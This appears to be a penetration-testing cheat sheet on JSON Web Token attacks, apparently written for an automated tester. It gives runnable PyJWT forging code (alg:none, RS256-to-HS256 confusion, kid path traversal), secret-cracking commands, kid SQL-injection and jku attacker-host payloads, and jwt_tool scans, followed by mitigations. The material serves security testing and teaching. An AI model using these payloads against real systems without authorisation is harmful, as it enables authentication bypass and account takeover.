# JSON Web Tokens (JWT)

## Overview

JWTs are stateless authentication tokens. Misimplementations turn the token itself into the attack surface — algorithm confusion, key confusion, weak secrets, and trust-boundary bypasses are common and high-impact.

## Token Structure

```
header.payload.signature
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwiaWF0IjoxNzAwMDAwMDAwfQ.<sig>
```

- **header**: alg, typ, optionally `kid`, `jku`, `x5u`, `x5c`, `jwk`
- **payload**: claims (sub, iat, exp, role, etc.) — base64url(JSON)
- **signature**: depends on alg — HMAC, RSA, ECDSA, etc.

Decode with: `echo "<token>" | cut -d. -f1-2 | tr '_-' '/+' | base64 -d`

## Vulnerabilities

### 1. `alg: none` Acceptance

Force the server to skip verification.

```python
import jwt
forged = jwt.encode({"sub": "admin", "role": "admin"}, key="", algorithm="none")
# Send as Authorization: Bearer <forged>
```

Detection: change `"alg":"HS256"` to `"alg":"none"` (also try `None`, `NONE`, `nOnE` for case-insensitive bypass), strip the signature segment, send.

### 2. Algorithm Confusion (RS256 → HS256)

If the server accepts HS256 with the public RSA key as the HMAC secret, you can forge tokens using only the public key.

```python
import jwt
# pub_key = server's RSA public key (PEM)
forged = jwt.encode({"sub": "admin"}, key=pub_key, algorithm="HS256")
```

Where to find the public key: `/.well-known/jwks.json`, OIDC discovery, server response headers, `jku` URLs.

### 3. Weak HMAC Secret

```bash
# Crack with hashcat (mode 16500 = JWT)
hashcat -a 0 -m 16500 token.txt /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt

# Or john
john --wordlist=rockyou.txt --format=HMAC-SHA256 token.txt

# Quick check with jwt_tool
jwt_tool -d /usr/share/wordlists/rockyou.txt -C <token>
```

If cracked, re-sign payloads at will:
```python
jwt.encode({"sub":"admin"}, "found-secret", algorithm="HS256")
```

### 4. `kid` Header Injection

The `kid` (key ID) is sometimes used to fetch the verification key from disk or DB. Common abuses:

- **Path traversal**: `"kid": "../../../../dev/null"` → key becomes empty bytes → sign with `""`.
- **SQL injection**: `"kid": "x' UNION SELECT 'attacker-known-key'-- "` → server returns attacker-controlled key.
- **Command injection**: rare but possible if the value is shelled out.

```python
import jwt
forged = jwt.encode({"sub":"admin"}, key=b"", algorithm="HS256",
                    headers={"kid":"../../../../dev/null"})
```

### 5. `jku` / `x5u` / `jwk` Header Abuse

These point the server at a JWKS the attacker can host. If the server fetches them blindly:

1. Generate keypair locally
2. Host the JWK at `https://attacker.com/keys.json`
3. Sign your token with private key, set `"jku":"https://attacker.com/keys.json"` in header
4. Server fetches your JWK, verifies your signature, accepts

Mitigations the server may have (and bypasses to try):
- Allowlist of hosts → SSRF or Host header smuggling
- Same-origin requirement → open redirect or path traversal in URL parsing

Embedded variant: `"jwk": {…full key…}` in header — even simpler if accepted.

### 6. Expired Token Acceptance

Some servers ignore `exp` entirely or accept large clock skew. Test with `exp` removed, `exp: 0`, `exp: -1`, `exp: 9999999999`.

### 7. Header / Claim Smuggling

Duplicate claims (`{"sub":"victim","sub":"admin"}`) — JSON parsers vary on which one wins.
Mixed-case claims (`{"role":"user","Role":"admin"}`) — depends on parser.
Unicode-normalization attacks (`admin` vs `аdmin` with Cyrillic а).

## Tooling

```bash
# Fast triage
jwt_tool <token>                          # decode + scan
jwt_tool -t https://target/api -rh "Authorization: Bearer <token>" -M at

# Algorithm confusion attack
jwt_tool <token> -X k -pk public.pem      # RS256→HS256 with provided public key

# Crack weak secret
jwt_tool <token> -C -d /path/to/wordlist.txt

# Full attack suite vs endpoint
jwt_tool -t https://target/api -rh "Authorization: Bearer <token>" -M pb
```

In tester-harness: use the `jwt-analyzer` tool. For custom forging, `execute-python-script` with PyJWT.

## Detection Workflow

1. Find a JWT (cookies, Authorization header, request body)
2. Decode header — note `alg`, `kid`, `jku`, `x5u`, `jwk`
3. Try `alg:none` first (10 seconds, sometimes wins)
4. Look for the public key — try RS256→HS256 confusion
5. Run dictionary attack on signature
6. Probe `kid` for path traversal / SQLi
7. If `jku`/`jwk` present: try external JWKS hosting
8. Test claim manipulation: privilege fields (`role`, `is_admin`, `groups`), audience (`aud`), issuer (`iss`)

## Mitigations (for blue side / writeups)

- Pin `alg` server-side; never trust the header's alg
- Use asymmetric algs only with strict key rotation; never accept HS* if RS* is your standard
- Validate `kid` against an allowlist of known IDs only
- Never fetch `jku`/`x5u` from token-controlled URLs
- Strong secrets (≥256 bits of entropy for HS256)
- Short `exp`, validate `iss` and `aud`

## References

- [JWT.io introduction](https://jwt.io/introduction)
- [Hashcat mode 16500 — JWT](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [jwt_tool README](https://github.com/ticarpi/jwt_tool)
- RFC 7519 (JWT), RFC 7515 (JWS), RFC 7517 (JWK), RFC 7518 (JWA)
